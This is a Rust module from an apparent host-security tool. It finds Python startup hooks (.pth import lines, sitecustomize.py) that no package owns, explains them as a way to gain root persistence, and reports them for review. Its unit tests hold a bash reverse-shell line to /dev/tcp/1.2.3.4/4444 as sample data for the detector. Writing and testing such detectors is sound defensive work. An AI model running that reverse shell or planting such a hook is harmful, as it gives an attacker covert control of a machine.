//! Python startup hooks.
//!
//! The interpreter runs code from its site directories every time it starts,
//! before the script it was asked to run:
//!
//! - any line of a `.pth` file that begins with `import` is executed;
//! - `sitecustomize.py` and `usercustomize.py` are imported automatically.
//!
//! On a box where root cron jobs, apt hooks and management agents are Python,
//! that is persistence which fires as root without any service, timer or
//! crontab entry to give it away. Packaged hooks exist (setuptools ships an
//! executable `.pth`), so only files no package owns are reported.
//!
//! This is read-only: the operator decides what a hook is before it goes.

use std::path::{Path, PathBuf};

use walkdir::WalkDir;

use crate::core::pkg::{PkgManager, detect_package_manager, is_package_owned};
use crate::core::scan::{read_text_file, references_untrusted_dir, suspicious_matches};
use crate::core::{Action, DefenderContext, Finding, Result, Severity, Verdict, collect_accounts};

/// System library roots holding `python*` directories.
const SYSTEM_LIB_ROOTS: &[&str] = &["/usr/lib", "/usr/local/lib", "/usr/lib64"];
/// Per-user library root, relative to the account's home directory.
const USER_LIB_ROOT: &str = ".local/lib";
/// How deep below a `python*` directory hooks are looked for:
/// `python3.10/sitecustomize.py` is depth 1, `python3/dist-packages/x.pth` depth 2.
const MAX_DEPTH: usize = 2;
/// Modules the interpreter imports by name at startup.
const CUSTOMIZE_MODULES: &[&str] = &["sitecustomize.py", "usercustomize.py"];

/// One startup hook a package did not install.
#[derive(Debug)]
pub struct Hook {
    /// The hook file.
    pub path: PathBuf,
    /// Lines that run code (for a `.pth`) or that look dangerous.
    pub lines: Vec<String>,
    /// Why it was flagged.
    pub reasons: Vec<&'static str>,
    /// Whether the code itself matches a known-dangerous pattern.
    pub dangerous: bool,
}

/// Report Python startup hooks that no package owns.
pub fn run(ctx: &DefenderContext) -> Result {
    let pm = detect_package_manager();
    let mut roots: Vec<PathBuf> = SYSTEM_LIB_ROOTS.iter().map(PathBuf::from).collect();
    if let Ok(accounts) = collect_accounts() {
        roots.extend(accounts.iter().map(|a| a.home.join(USER_LIB_ROOT)));
    }

    let candidates: Vec<PathBuf> = roots.iter().flat_map(|r| hook_candidates(r)).collect();
    ctx.debug(&format!(
        "{} Python startup file(s) found",
        candidates.len()
    ));

    let mut flagged = 0u32;
    for path in candidates {
        if let Some(hook) = inspect(&path, pm) {
            flagged += 1;
            report(ctx, &hook);
        }
    }

    ctx.log_msg(&format!(
        "[✓] Python startup hook audit: {} unpackaged hook(s)",
        flagged
    ));
    Ok(())
}

/// `.pth`, `sitecustomize.py` and `usercustomize.py` files under the
/// `python*` directories of `lib_root`.
fn hook_candidates(lib_root: &Path) -> Vec<PathBuf> {
    let Ok(entries) = std::fs::read_dir(lib_root) else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter(|e| e.file_name().to_string_lossy().starts_with("python"))
        .flat_map(|e| {
            WalkDir::new(e.path())
                .max_depth(MAX_DEPTH)
                .into_iter()
                .filter_map(|x| x.ok())
                .filter(|x| x.file_type().is_file())
                .map(|x| x.into_path())
                .filter(|p| is_hook_name(p))
                .collect::<Vec<_>>()
        })
        .collect()
}

/// Whether the interpreter treats a file with this name as a startup hook.
fn is_hook_name(path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    name.ends_with(".pth") || CUSTOMIZE_MODULES.contains(&name)
}

/// Judge one candidate. `None` when a package owns it or it runs nothing.
fn inspect(path: &Path, pm: PkgManager) -> Option<Hook> {
    // An unknown package manager counts as owned, as everywhere in the crate.
    if is_package_owned(&path.to_string_lossy(), pm) {
        return None;
    }
    let contents = read_text_file(path).unwrap_or_default();
    let is_pth = path.extension().is_some_and(|x| x == "pth");
    classify(path, &contents, is_pth)
}

/// Decide whether an unpackaged hook file is worth reporting, from its text.
///
/// A `.pth` with no `import` line only extends `sys.path`; it matters when a
/// path it adds is world-writable. A customize module always runs code.
pub fn classify(path: &Path, contents: &str, is_pth: bool) -> Option<Hook> {
    let mut reasons = Vec::new();
    let mut lines = Vec::new();

    if is_pth {
        lines = executable_pth_lines(contents);
        if !lines.is_empty() {
            reasons.push("runs code at every interpreter start");
        }
        let writable: Vec<String> = contents
            .lines()
            .map(str::trim)
            .filter(|l| l.starts_with('/') && references_untrusted_dir(&format!("{l}/")))
            .map(str::to_string)
            .collect();
        if !writable.is_empty() {
            reasons.push("adds a world-writable directory to sys.path");
            lines.extend(writable);
        }
    } else {
        reasons.push("imported automatically at every interpreter start");
    }

    if reasons.is_empty() {
        return None;
    }
    let dangerous_code = suspicious_matches(contents);
    let dangerous = !dangerous_code.is_empty();
    reasons.extend(dangerous_code);
    Some(Hook {
        path: path.to_path_buf(),
        lines,
        reasons,
        dangerous,
    })
}

/// `.pth` lines the interpreter executes: those starting with `import`
/// followed by a space or tab (see the `site` module documentation).
pub fn executable_pth_lines(contents: &str) -> Vec<String> {
    contents
        .lines()
        .filter(|l| l.starts_with("import ") || l.starts_with("import\t"))
        .map(str::to_string)
        .collect()
}

/// Emit a finding for one unpackaged hook.
fn report(ctx: &DefenderContext, hook: &Hook) {
    ctx.log_evidence_file(&hook.path);
    let severity = if hook.dangerous {
        Severity::Critical
    } else {
        Severity::High
    };
    let shown = if hook.lines.is_empty() {
        "(whole module)".to_string()
    } else {
        hook.lines.join("\n")
    };
    ctx.emit(
        Finding::new(
            severity,
            "python_startup",
            format!("Unpackaged Python startup hook {}", hook.path.display()),
            format!(
                "File: {}\nReasons: {}\nCode:\n{}",
                hook.path.display(),
                hook.reasons.join(", "),
                shown
            ),
        )
        .with_path(hook.path.clone())
        .with_context("reasons", hook.reasons.join(", "))
        .with_context("code", shown)
        .with_verdict(
            Verdict::Investigate,
            "No package installed this file, and Python runs it before every script, \
             including root cron jobs and apt hooks. If you did not put it there, \
             quarantine it.",
        )
        .with_action(Action::Delete(hook.path.clone())),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_import_lines_execute() {
        let pth = "/opt/lib\nimport os; os.system('id')\n# import nothing\n  import indented\nimport\tsys\n";
        assert_eq!(
            executable_pth_lines(pth),
            vec!["import os; os.system('id')", "import\tsys"]
        );
    }

    #[test]
    fn a_path_only_pth_is_ignored() {
        assert!(classify(Path::new("x.pth"), "/opt/vendor/lib\n", true).is_none());
    }

    #[test]
    fn an_executing_pth_is_reported() {
        let hook = classify(Path::new("x.pth"), "import evil\n", true).unwrap();
        assert_eq!(hook.lines, vec!["import evil"]);
    }

    #[test]
    fn a_pth_adding_tmp_to_the_path_is_reported() {
        let hook = classify(Path::new("x.pth"), "/tmp/.x\n", true).unwrap();
        assert!(
            hook.reasons
                .contains(&"adds a world-writable directory to sys.path")
        );
    }

    #[test]
    fn a_customize_module_is_always_reported() {
        let hook = classify(Path::new("sitecustomize.py"), "", false).unwrap();
        assert!(!hook.dangerous);
    }

    #[test]
    fn a_reverse_shell_hook_is_dangerous() {
        let code = "import os; os.system('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1')\n";
        assert!(classify(Path::new("x.pth"), code, true).unwrap().dangerous);
    }

    #[test]
    fn hook_names() {
        assert!(is_hook_name(Path::new(
            "/usr/lib/python3/dist-packages/a.pth"
        )));
        assert!(is_hook_name(Path::new(
            "/usr/lib/python3.10/sitecustomize.py"
        )));
        assert!(!is_hook_name(Path::new("/usr/lib/python3.10/site.py")));
    }

    #[test]
    fn candidates_are_found_below_python_dirs_only() {
        let tmp = tempfile::TempDir::new().unwrap();
        let site = tmp.path().join("python3.10/site-packages");
        std::fs::create_dir_all(&site).unwrap();
        std::fs::write(site.join("evil.pth"), "import x\n").unwrap();
        std::fs::create_dir_all(tmp.path().join("other")).unwrap();
        std::fs::write(tmp.path().join("other/evil.pth"), "import x\n").unwrap();

        let found = hook_candidates(tmp.path());
        assert_eq!(found, vec![site.join("evil.pth")]);
    }
}
